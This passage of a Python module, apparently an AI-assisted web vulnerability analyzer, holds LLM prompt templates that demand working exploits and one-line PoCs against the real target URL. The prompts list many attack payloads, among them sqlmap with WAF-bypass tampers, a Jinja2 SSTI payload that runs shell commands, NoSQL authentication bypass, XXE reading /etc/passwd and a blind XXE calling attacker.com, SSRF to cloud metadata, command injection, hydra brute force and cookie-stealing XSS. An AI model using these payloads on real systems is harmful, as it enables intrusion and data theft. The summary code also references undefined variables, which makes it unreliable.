     * jsdelivr.net, unpkg.com, cdnjs.cloudflare.com
     * Third-party libraries (Bootstrap, jQuery, React)
   - If source map URL contains CDN domain, mark as FALSE POSITIVE or INFO at most
   - Only report source maps from the SAME DOMAIN as the target

G) Vulnerability Grouping:
   - When you see MULTIPLE similar vulnerabilities (e.g., index.bak, index.old, index.backup):
     * These should be treated as ONE vulnerability with multiple evidence points
     * In validation_reasoning, note: "Multiple backup files detected: [list]"
     * Set confidence higher (0.90+) when multiple variants exist
   - Group by:
     * Same base file (config.bak, config.old → "config backup files")
     * Same vulnerability type (multiple missing headers → "missing security headers")
     * Same affected component (multiple jQuery versions → "outdated jQuery library")

H) Advanced Attack Validation:
   - SSTI (Server-Side Template Injection):
     * CRITICAL: Validate actual code execution, not just template reflection
     * Jinja2: Look for sandbox bypass evidence (lipsum, cycler, joiner globals)
     * Check if {{{{7*7}}}} returns "49" vs "{{{{7*7}}}}" (actual execution vs reflection)
     * Flask: Validate if config/secrets are exposed
   - NoSQL Injection:
     * Array Injection: username[$ne]=admin - validates if authentication was bypassed
     * SSJI: $where with JavaScript - check for "authenticated" or user data in response
     * ReDoS: Regex injection causing timeout is REAL vulnerability (HIGH severity)
   - XXE (XML External Entity):
     * Validate file content in response (root:x:0:0, bin:x:1:1)
     * Blind XXE: Mark as "requires OOB callback server" - still CRITICAL
     * XXE via SSRF: Check for cloud metadata (ami-id, instance-id)
   - SQL Injection with WAF:
     * If WAF detected but SQLMap succeeded, note bypass technique used
     * Tamper scripts: space2comment, between, randomcase
     * Time-based is more reliable against WAF than boolean-based
   - WAF Bypass:
     * User-Agent bypass: Googlebot, Bingbot whitelisted
     * Encoding bypass: Double encoding, unicode normalization
     * Case variation: SeLeCt, UnIoN, InSeRt

EXPLOIT REQUIREMENTS BY VULNERABILITY TYPE:
- Missing Headers/Clickjacking: Create HTML file that embeds target in iframe and demonstrates clickjacking
- Exposed Files (.DS_Store, .git, etc): curl command to download and parse sensitive data
- Admin Panel Exposed: Credential stuffing script or brute force approach
- Cookie Issues: JavaScript to steal cookies, curl to test without flags
- Server/Tech Disclosure: Commands to fingerprint and find CVEs for that version
- SQL Injection: sqlmap command with exact parameters, manual payload WITH WAF bypass (--tamper=space2comment,between,randomcase)
- XSS: JavaScript payload for cookie theft or DOM manipulation
- SSRF: Curl command to access internal resources
- Directory Traversal: Exact path traversal payloads
- Insecure Connection/No HTTPS: curl showing redirect behavior or lack thereof
- Technology Disclosure: curl command that extracts the specific header revealing the technology
- SSTI (Server-Side Template Injection): 
  * Jinja2: Use sandbox bypass payloads like {{{{lipsum.__globals__['os'].popen('id').read()}}}}
  * Validate payload execution, not just template reflection
  * Check for Flask secret key exposure via {{{{config}}}}
- NoSQL Injection:
  * MongoDB: Validate array injection username[$ne]=admin OR operator injection {"$gt":""}
  * Check for SSJI (Server-Side JavaScript Injection) via $where
  * Validate authentication bypass, not just parameter acceptance
- XXE (XML External Entity):
  * Validate file read with actual content (root:, bin:, etc)
  * For blind XXE, note if OOB callback server is needed
  * Check for SSRF via XXE to cloud metadata (169.254.169.254)
- WAF Bypass:
  * Document which WAF was detected (Cloudflare, ModSecurity, AWS WAF)
  * Show specific bypass technique used (user-agent, encoding, case variation)
  * Provide curl command that successfully bypasses the WAF

INFORMATIONAL FINDINGS (Validate carefully):
- Missing security headers are REAL findings, but common
  * Validate the header is truly missing: curl -I {url} | grep -i "Header-Name"
  * Provide PoC showing how absence enables attacks (XSS for missing CSP, clickjacking for missing X-Frame-Options)
  * REQUIRED: Generate SPECIFIC PoC for each header:
    - Missing CSP: curl -s {url} | grep -E '<script|onclick|onerror' && echo "XSS possible - no CSP protection" OR provide XSS payload example
    - Missing X-Frame-Options: echo '<iframe src="{url}" width="100%" height="500"></iframe>' > clickjack.html && echo "Clickjacking possible"
    - Missing X-Content-Type-Options: curl -s {url}/uploads/ --head | grep "Content-Type" && echo "MIME sniffing possible"
    - Insecure Cookies: curl -I {url} | grep -i "Set-Cookie" | grep -v -E "HttpOnly|Secure" && echo "Session hijacking via XSS/MITM"
    - Server Version: curl -I {url} | grep "Server:" | awk '{{print $2}}' | xargs -I{{}} searchsploit {{}} 2>/dev/null
- Version disclosure is INFO unless version has known vulnerabilities
  * Search for CVEs: searchsploit "{software} {version}"
  * If CVEs exist, upgrade severity to MEDIUM/HIGH
- Outdated/EOL software:
  * Validate version is actually outdated: compare with latest stable release
  * Check for known vulnerabilities: cve.mitre.org, nvd.nist.gov
  * If no CVEs found but EOL, severity = LOW/MEDIUM
  * If CVEs exist, severity = HIGH/CRITICAL

LANGUAGE REQUIREMENT (MANDATORY):
- ALL text MUST be in ENGLISH
- Do NOT write in Spanish, Portuguese, French, or any other language
- Use English for: validation_reasoning, poc, poc_command, exploit_code, ai_notes
- Violation of this rule makes the response invalid

IMPORTANT POC RULES:
1. Each vulnerability MUST have a UNIQUE poc_command that specifically EXPLOITS this vulnerability
2. NEVER use generic "curl -I {target}" - this is verification, not exploitation
3. PoC must DEMONSTRATE the security impact, not just verify the condition exists

EXAMPLES OF GOOD vs BAD PoCs:

BAD PoC (generic verification):
  curl -I {url}
  
GOOD PoCs (specific exploitation):
  - SQL Injection: sqlmap -u "{url}?id=1" --batch --dbs --technique=BT --tamper=space2comment,between,randomcase --level=2
  - SQL Injection (WAF Bypass): sqlmap -u "{url}?id=1" --batch --tamper=space2comment,between,randomcase --delay=1 --randomize=parameter
  - XSS: curl "{url}?search=<script>alert(document.cookie)</script>" -v
  - Path Traversal: curl "{url}/../../../etc/passwd" -v
  - Admin Panel Exposed: hydra -L users.txt -P passwords.txt {url} http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
  - .git Exposed (VALIDATED): curl -s {url}/.git/config | grep -E '^\[core\]|^\[remote' && wget -r {url}/.git/ && git-dumper {url}/.git/ output/
  - .git False Positive (SPA): curl -s {url}/.git/config | head -5 | grep '<html>' && echo "FALSE POSITIVE - SPA fallback, not real .git"
  - Backup File (VALIDATED): curl -s {url}/config.bak | head -10 | grep -E 'password|database|DB_' && echo "REAL BACKUP FILE"
  - Backup File False Positive (SPA): curl -s {url}/config.bak | head -5 | grep '<html>' && echo "FALSE POSITIVE - SPA fallback"
  - Source Map (VALIDATED): curl -s {url}/main.js.map | jq '.sources' && echo "REAL SOURCE MAP with code"
  - Source Map False Positive (SPA): curl -s {url}/main.js.map | head -5 | grep '<html>' && echo "FALSE POSITIVE - SPA fallback"
  - SSTI (Jinja2 Sandbox Bypass): curl "{url}?name={{{{lipsum.__globals__['os'].popen('id').read()}}}}" -v
  - SSTI (Flask Secret Extraction): curl "{url}?name={{{{config.items()}}}}" | grep SECRET_KEY
  - NoSQL Injection (Array): curl "{url}/login?username[$ne]=admin&password[$ne]=wrong" -v
  - NoSQL Injection (SSJI): curl -X POST "{url}/api/login" -H "Content-Type: application/json" -d '{{"username":{{"$where":"this.username==\\"admin\\" || \\"1\\"==\\"1\\""}}}}'
  - XXE (File Read): curl -X POST "{url}/api/xml" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
  - XXE (Blind OOB - requires callback): curl -X POST "{url}/api/xml" -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/xxe.dtd">%xxe;]><root></root>'
  - SSRF: curl "{url}/proxy?url=http://169.254.169.254/latest/meta-data/"
  - Command Injection: curl "{url}/ping?host=127.0.0.1;whoami" -v
  - Directory Traversal: gobuster dir -u {url} -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
  - Outdated Software (PHP 5.6): searchsploit "PHP 5.6" && curl https://www.cvedetails.com/version-list/74/128/1/PHP-PHP.html
  - WAF Bypass (Googlebot UA): curl -H "User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)" {url}/admin

4. For informational findings (missing headers, version disclosure), provide reconnaissance commands:
   - Missing CSP: curl -I {url} | grep -i "Content-Security-Policy" || echo "CSP missing - XSS possible"
   - Server disclosure: curl -I {url} | grep "Server:" && searchsploit "Apache 2.2.15"
   
5. If you cannot create a meaningful exploit, mark is_false_positive: true or set confidence < 0.7

RESPOND WITH VALID JSON ONLY (no markdown, no code blocks):
{{
    "vulnerability_type": "{vuln_type}",
    "validated": true,
    "is_false_positive": false,
    "confidence": 0.85,
    "validation_reasoning": "Technical explanation of why this is exploitable",
    "exploit_code": "SHORT exploit script (MAX 15 lines). For informational findings like missing headers, use empty string or simple curl command. NO long scripts for simple checks.",
    "poc_command": "ONE-LINER command using the ACTUAL target URL (no placeholders like <URL>, <AUTH>, <RESOURCE>). Example: curl -sI https://actual-target.com | grep -i header-name",
    "remediation_code": "Code fix with actual configuration or code changes",
    "severity_adjustment": "CRITICAL/HIGH/MEDIUM/LOW/INFO or unchanged",
    "ai_notes": "Attack chain possibilities, data that could be exfiltrated, privilege escalation paths",
    
    "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    "cvss_score": 9.8,
    "cvss_severity": "CRITICAL",
    
    "contextual_analysis": {{
        "location": "authentication flow|payment process|admin panel|public endpoint|api",
        "sensitivity": "high|medium|low",
        "original_severity": "MEDIUM",
        "adjusted_severity": "CRITICAL",
        "reasoning": "Specific reason for severity adjustment based on context"
    }},
    
    "exploitation_assessment": {{
        "requires_auth": false,
        "waf_detected": false,
        "waf_type": "cloudflare|akamai|none",
        "rate_limit": false,
        "complexity": "LOW|MEDIUM|HIGH",
        "time_to_exploit": "< 5 minutes|1-2 hours|1+ days",
        "skill_required": "beginner|intermediate|advanced",
        "public_exploits": true
    }},
    
    "references": [
        "CWE-89: SQL Injection",
        "OWASP A03:2021 - Injection",
        "CAPEC-66: SQL Injection"
    ]
}}

CRITICAL RULES:
1. You MUST provide exploit_code and poc_command. These fields cannot be null or empty.
2. NEVER use example.com URLs - always use the ACTUAL target URL: {target}
3. NEVER invent new vulnerabilities - only validate what was found by the scanner.
4. If you cannot validate the vulnerability, mark it as is_false_positive: true
5. ALWAYS calculate CVSS score and vector
6. ALWAYS analyze context (endpoint location, sensitivity)
7. ALWAYS assess exploitation complexity (auth, WAF, rate limits)
8. ALWAYS provide CWE/OWASP/CAPEC references"""

        response = self.provider.generate_with_retry(prompt, self.SYSTEM_PROMPT)
        
        # Parse JSON response
        try:
            # Clean response - remove markdown code blocks if present
            cleaned = response.strip()
            if cleaned.startswith("```"):
                cleaned = re.sub(r'^```(?:json)?\n?', '', cleaned)
                cleaned = re.sub(r'\n?```$', '', cleaned)
            
            data = json.loads(cleaned)
            
            # Validate and fix response
            vuln_type = data.get("vulnerability_type", "")
            original_type = vuln.get('type')
            original_desc = vuln.get('description', '')
            
            # Fix "unknown" types - use original vulnerability type or infer from description
            # Handle None, empty string, "unknown", or whitespace
            if (not vuln_type or 
                vuln_type.lower() in ["unknown", "none"] or 
                vuln_type.strip() == "" or
                vuln_type == "null"):
                
                # Try original type first
                if original_type and original_type.lower() not in ["unknown", "none", ""]:
                    vuln_type = original_type
                else:
                    # Infer type from description for common patterns
                    desc_lower = original_desc.lower()
                    if "content-security-policy" in desc_lower or "csp" in desc_lower or "xss and injection" in desc_lower:
                        vuln_type = "Security Misconfiguration: Missing CSP Header"
                    elif "clickjacking" in desc_lower or "x-frame" in desc_lower:
                        vuln_type = "Security Misconfiguration: Missing X-Frame-Options"
                    elif "xss" in desc_lower and ("protection" in desc_lower or "browser" in desc_lower):
                        vuln_type = "Security Misconfiguration: Missing XSS Protection Header"
                    elif "hsts" in desc_lower or "forces https" in desc_lower or "strict-transport" in desc_lower:
                        vuln_type = "Security Misconfiguration: Missing HSTS Header"
                    elif "mime" in desc_lower and "sniff" in desc_lower:
                        vuln_type = "Security Misconfiguration: Missing X-Content-Type-Options"
                    elif "referrer" in desc_lower and "policy" in desc_lower:
                        vuln_type = "Security Misconfiguration: Missing Referrer-Policy"
                    elif "permissions-policy" in desc_lower or "feature-policy" in desc_lower:
                        vuln_type = "Security Misconfiguration: Missing Permissions-Policy"
                    elif "x-powered-by" in desc_lower or ("reveals" in desc_lower and "technology" in desc_lower):
                        vuln_type = "Information Disclosure: X-Powered-By Header"
                    else:
                        vuln_type = original_type or "Security Misconfiguration"
                
                data["vulnerability_type"] = vuln_type
            
            data["original_vulnerability"] = {
                "type": vuln.get('type'),
                "severity": vuln.get('severity'),
                "url": vuln.get('url', vuln.get('location')),
                "source": vuln.get('source'),
                "description": vuln.get('description')
            }
            
            # Filter empty or generic exploits
            poc = data.get("poc_command", "")
            exploit = data.get("exploit_code", "")
            
            # Clear PoCs with invented random paths (e.g., /HweQ9g4N.asa, /abc123xyz.php)
            if poc:
                # Check for invented paths with random alphanumeric strings
                import re
                random_path_patterns = [
                    r'/[A-Za-z0-9]{6,12}\.(asa|asp|aspx|php|jsp|txt|bak)',  # /HweQ9g4N.asa
                    r'/[A-Z]{2}[a-z]{2}[0-9]{2}[A-Z]{2}',  # /XyZz12AB
                    r'/test[0-9a-f]{4,}',  # /test1234abcd
                ]
                for pattern in random_path_patterns:
                    if re.search(pattern, poc):
                        print(f"    [!] Detected invented path in PoC, clearing: {poc[:80]}")
                        data["poc_command"] = ""
                        break
            
            # Clear generic PoCs that provide no value
            if poc and self._is_generic_poc(poc):
                data["poc_command"] = ""
                
            # Clear empty exploits
            if exploit and not exploit.strip():
                data["exploit_code"] = ""
            
            # Normalize "N/A" responses to empty strings
            if data.get("exploit_code") in ["N/A", "n/a", "NA", "None", "null"]:
                data["exploit_code"] = ""
            if data.get("poc_command") in ["N/A", "n/a", "NA", "None", "null"]:
                data["poc_command"] = ""
            if data.get("remediation_code") in ["N/A", "n/a", "NA", "None", "null"]:
                data["remediation_code"] = ""
            
            # Ensure all new fields exist with default values if missing
            if "cvss_vector" not in data:
                # Calculate default CVSS based on severity
                severity = vuln.get('severity', 'MEDIUM').upper()
                if severity == 'CRITICAL':
                    data["cvss_vector"] = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
                    data["cvss_score"] = 9.8
                elif severity == 'HIGH':
                    data["cvss_vector"] = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H"
                    data["cvss_score"] = 8.8
                elif severity == 'MEDIUM':
                    data["cvss_vector"] = "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N"
                    data["cvss_score"] = 6.1
                elif severity == 'LOW':
                    data["cvss_vector"] = "CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:L/I:N/A:N"
                    data["cvss_score"] = 3.1
                else:  # INFO
                    data["cvss_vector"] = "CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:L/A:N"
                    data["cvss_score"] = 2.6
                data["cvss_severity"] = severity
            
            if "contextual_analysis" not in data:
                vuln_url = vuln.get('url', vuln.get('location', ''))
                location_type = "public endpoint"
                sensitivity = "low"
                if any(auth_keyword in str(vuln_url).lower() for auth_keyword in ['login', 'auth', 'signin', 'session']):
                    location_type = "authentication flow"
                    sensitivity = "high"
                elif any(pay_keyword in str(vuln_url).lower() for pay_keyword in ['payment', 'checkout', 'billing']):
                    location_type = "payment process"
                    sensitivity = "high"
                elif any(admin_keyword in str(vuln_url).lower() for admin_keyword in ['admin', 'dashboard', 'panel']):
                    location_type = "admin panel"
                    sensitivity = "high"
                elif 'api' in str(vuln_url).lower():
                    location_type = "api"
                    sensitivity = "medium"
                    
                data["contextual_analysis"] = {
                    "location": location_type,
                    "sensitivity": sensitivity,
                    "original_severity": vuln.get('severity', 'MEDIUM'),
                    "adjusted_severity": data.get("severity_adjustment", vuln.get('severity', 'MEDIUM')),
                    "reasoning": f"Found in {location_type} with {sensitivity} sensitivity"
                }
            
            if "exploitation_assessment" not in data:
                requires_auth = any(auth_keyword in str(vuln.get('url', '')).lower() for auth_keyword in ['login', 'auth', 'dashboard', 'admin'])
                waf_detected = "cloudflare" in str(vuln.get('description', '')).lower() or "waf" in str(vuln.get('description', '')).lower()
                
                data["exploitation_assessment"] = {
                    "requires_auth": requires_auth,
                    "waf_detected": waf_detected,
                    "waf_type": "cloudflare" if waf_detected else "none",
                    "rate_limit": False,
                    "complexity": "HIGH" if waf_detected or requires_auth else "LOW",
                    "time_to_exploit": "< 5 minutes",
                    "skill_required": "intermediate",
                    "public_exploits": False
                }
            
            if "references" not in data or not data["references"]:
                # Map common vulnerability types to CWE/OWASP/CAPEC
                vuln_type_lower = vuln.get('type', '').lower()
                desc_lower = vuln.get('description', '').lower()
                refs = []
                
                if 'sql' in vuln_type_lower or 'sql' in desc_lower:
                    refs = ["CWE-89: SQL Injection", "OWASP A03:2021 - Injection", "CAPEC-66: SQL Injection"]
                elif 'xss' in vuln_type_lower or 'cross-site scripting' in desc_lower:
                    refs = ["CWE-79: Cross-site Scripting", "OWASP A03:2021 - Injection", "CAPEC-86: XSS"]
                elif 'csrf' in vuln_type_lower or 'cross-site request' in desc_lower:
                    refs = ["CWE-352: Cross-Site Request Forgery", "OWASP A01:2021 - Broken Access Control", "CAPEC-62: CSRF"]
                elif 'auth' in vuln_type_lower or 'authentication' in desc_lower:
                    refs = ["CWE-287: Improper Authentication", "OWASP A07:2021 - Identification and Authentication Failures", "CAPEC-114: Authentication Abuse"]
                elif 'header' in vuln_type_lower or 'header' in desc_lower or 'csp' in vuln_type_lower:
                    refs = ["CWE-693: Protection Mechanism Failure", "OWASP A05:2021 - Security Misconfiguration"]
                elif 'xxe' in vuln_type_lower or 'xml' in desc_lower:
                    refs = ["CWE-611: Improper Restriction of XML External Entity", "OWASP A05:2021 - Security Misconfiguration", "CAPEC-221: XXE"]
                elif 'path' in vuln_type_lower or 'traversal' in desc_lower:
                    refs = ["CWE-22: Path Traversal", "OWASP A01:2021 - Broken Access Control", "CAPEC-126: Path Traversal"]
                elif 'ssrf' in vuln_type_lower:
                    refs = ["CWE-918: Server-Side Request Forgery", "OWASP A10:2021 - Server-Side Request Forgery", "CAPEC-664: SSRF"]
                elif 'deserial' in vuln_type_lower:
                    refs = ["CWE-502: Deserialization of Untrusted Data", "OWASP A08:2021 - Software and Data Integrity Failures", "CAPEC-586: Object Injection"]
                elif 'disclosure' in vuln_type_lower or 'information' in vuln_type_lower:
                    refs = ["CWE-200: Exposure of Sensitive Information", "OWASP A02:2021 - Cryptographic Failures", "CAPEC-116: Information Disclosure"]
                else:
                    refs = ["CWE-693: Protection Mechanism Failure", "OWASP A05:2021 - Security Misconfiguration"]
                
                data["references"] = refs
            
            # Sanitize AI response to replace example.com with actual target
            data = sanitize_ai_response(data, target)
            return data
        except json.JSONDecodeError as e:
            return {
                "vulnerability_type": vuln.get('type'),
                "validated": False,
                "is_false_positive": False,
                "confidence": 0.5,
                "validation_reasoning": f"Could not parse AI response: {str(e)[:100]}",
                "ai_raw_response": response[:500],
                "original_vulnerability": {
                    "type": vuln.get('type'),
                    "severity": vuln.get('severity'),
                    "url": vuln.get('url', vuln.get('location'))
                }
            }
    
    def _batch_analyze(self, vulns: List[Dict], target: str, ai_context: Optional[Dict] = None) -> List[Dict]:
        """Batch analyze multiple vulnerabilities for efficiency"""
        
        vuln_summary = "\n".join([
            f"{i+1}. [{v.get('severity', 'Unknown')}] {v.get('type', 'Unknown')}: {v.get('description', 'No desc')[:100]}"
            for i, v in enumerate(vulns)
        ])

        context_block = ""
        if ai_context:
            try:
                context_block = json.dumps(ai_context, indent=2)[:2000]
            except Exception:
                context_block = ""
        
        prompt = f"""Analyze these {len(vulns)} lower-severity vulnerabilities found on {target}.
For each one, provide quick validation AND a simple PoC command.

Context from previous phases:
{context_block or 'Minimal context'}

VULNERABILITIES:
{vuln_summary}

RESPOND WITH VALID JSON ONLY (no markdown, just raw JSON):
{{
    "analyses": [
        {{
            "index": 1,
            "vulnerability_type": "string",
            "likely_real": true,
            "confidence": 0.8,
            "brief_notes": "Why this is exploitable",
            "quick_poc": "Single curl/wget/nmap command to verify"
        }}
    ]
}}

CRITICAL RULES:
1. Every vulnerability MUST have a quick_poc command using the REAL target URL: {target}
2. NEVER use example.com - always use the actual target
3. Only analyze the vulnerabilities listed above - do NOT invent new ones
4. If a vulnerability seems like a false positive, set likely_real: false"""

        response = self.provider.generate_with_retry(prompt, self.SYSTEM_PROMPT)
        
        try:
            cleaned = response.strip()
            if cleaned.startswith("```"):
                cleaned = re.sub(r'^```(?:json)?\n?', '', cleaned)
                cleaned = re.sub(r'\n?```$', '', cleaned)
            
            data = json.loads(cleaned)
            
            results = []
            for analysis in data.get("analyses", []):
                idx = analysis.get("index", 1) - 1
                if 0 <= idx < len(vulns):
                    result = {
                        "vulnerability_type": vulns[idx].get('type'),
                        "validated": analysis.get("likely_real", True),
                        "is_false_positive": not analysis.get("likely_real", True),
                        "confidence": analysis.get("confidence", 0.5),
                        "validation_reasoning": analysis.get("brief_notes", ""),
                        "poc_command": analysis.get("quick_poc", ""),
                        "original_vulnerability": {
                            "type": vulns[idx].get('type'),
                            "severity": vulns[idx].get('severity'),
                            "url": vulns[idx].get('url', vulns[idx].get('location'))
                        }
                    }
                    # Sanitize to replace example.com with actual target
                    result = sanitize_ai_response(result, target)
                    results.append(result)
            return results
        except Exception as e:
            print(f"    [!] Batch parse error: {e}")
            return []
    
    def _generate_summary(self, validations: List[Dict], target: str) -> Dict[str, Any]:
        """Generate technical remediation priority"""
        
        confirmed = [v for v in validations if v.get("validated") and not v.get("is_false_positive")]
        
        if not confirmed:
            return {
                "remediation_priority": []
            }
        
        # Analyze vulnerability landscape
        severity_counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0, "INFO": 0}
        vuln_types = {}
        
        for v in confirmed:
            sev = v.get("severity_adjustment") or v.get("original_vulnerability", {}).get("severity", "MEDIUM")
            sev = sev.upper()
            severity_counts[sev] = severity_counts.get(sev, 0) + 1
            
            vtype = v.get("vulnerability_type", "Unknown")
            vuln_types[vtype] = vuln_types.get(vtype, 0) + 1
        
        vuln_list = "\n".join([
            f"- [{v.get('severity_adjustment', 'MEDIUM')}] {v.get('vulnerability_type', 'Unknown')}: {v.get('validation_reasoning', 'N/A')[:150]}"
            for v in confirmed[:20]
        ])
        
        prompt = f"""You are analyzing penetration test results for {target}.

CONFIRMED VULNERABILITIES:
{vuln_list}

SEVERITY BREAKDOWN:
- Critical: {severity_counts['CRITICAL']}
- High: {severity_counts['HIGH']}  
- Medium: {severity_counts['MEDIUM']}
- Low: {severity_counts['LOW']}

Your tasks:
1. Create prioritized remediation list ordered by ACTUAL RISK (Severity × Exploitability)
2. IDENTIFY ATTACK CHAINS: Analyze if multiple vulnerabilities can be chained together
3. Classify remediation by timeframe (immediate, short-term, long-term)

RULES:
1. NO business impact speculation (no "$2M fines", "100K records stolen", etc.)
2. NO time/cost estimates (no "1 month effort", "160 hours × $50")
3. NO generic executive summaries
4. ONLY technical remediations with SPECIFIC actions
5. Group similar vulnerabilities together
6. Provide EXACT commands/config when possible

ATTACK CHAIN ANALYSIS:
- Look for vulnerabilities that can be combined for greater impact
- Example: "SQLi in /api/users → Extract admin hash → Weak hash → Crack → Login /admin → XSS in admin panel"
- Example: "Config file exposure → DB credentials → SQLi → Full database dump"
- Assign combined severity (e.g., 3x MEDIUM vulns chained = CRITICAL path)

REMEDIATION TIMEFRAMES:
- immediate: < 1 hour actions (block endpoint, disable feature, emergency patch)
- short_term: 1-7 days (code fixes, config changes, proper patches)
- long_term: 1+ months (architecture changes, training, process improvements)

RESPOND WITH VALID JSON ONLY:
{{
    "attack_chains": [
        {{
            "chain_id": 1,
            "vulnerabilities": ["vuln_type_1", "vuln_type_2", "vuln_type_3"],
            "attack_path": "Step-by-step attack path description",
            "combined_severity": "CRITICAL",
            "time_to_exploit": "< 30 minutes",
            "impact": "Technical impact description"
        }}
    ],
    "remediation_priority": [
        {{
            "priority": 1,
            "vulnerability": "Specific vulnerability or group",
            "severity": "CRITICAL|HIGH|MEDIUM|LOW",
            "timeframe": "immediate|short_term|long_term",
            "action": "EXACT technical remediation",
            "affected_urls": ["list", "of", "URLs"],
            "technical_notes": "Why this matters technically",
            "breaks_attack_chain": true
        }}
    ]
}}

Order by: CRITICAL → HIGH → MEDIUM → LOW, within each severity by exploitability.
If attack chains exist, prioritize remediations that BREAK THE CHAIN at earliest point."""

        response = self.provider.generate_with_retry(prompt, self.SYSTEM_PROMPT)
        
        try:
            cleaned = response.strip()
            if cleaned.startswith("```"):
                cleaned = re.sub(r'^```(?:json)?\n?', '', cleaned)
                cleaned = re.sub(r'\n?```$', '', cleaned)
            
            result = json.loads(cleaned)
            result["risk_score"] = risk_score
            result["severity_breakdown"] = severity_counts
            result["exploitable_count"] = has_exploits
            result["total_confirmed"] = len(confirmed)
            result["contradictions_detected"] = contradictions
            return result
        except Exception as e:
            print(f"    [!] Summary parse error: {e}")
            return {
                "attack_chains": [],
                "remediation_priority": [],
                "risk_score": risk_score,
                "contradictions_detected": contradictions
            }


# For backward compatibility - this is what celery_app.py imports
AIVulnerabilityAnalyzer = EnhancedAIAnalyzer


if __name__ == "__main__":
    import sys
    
    print("Enhanced AI Vulnerability Analyzer")
    print("="*50)
    print("\nUsage: This module is imported by the scan system")
    print("It runs automatically when use_ai=True in scan config")
    print("\nSupported providers:")
    print("  - openai (GPT-4 Turbo)")
    print("  - anthropic (Claude 3.5 Sonnet)")
    print("  - gemini (Gemini 1.5 Pro)")
    print("\nFeatures:")
    print("  ✓ Vulnerability validation")
    print("  ✓ False positive detection")
    print("  ✓ Exploit/PoC generation")
    print("  ✓ Executive summaries")
    print("  ✓ Attack scenario analysis")
    print("  ✓ Prioritized remediation")
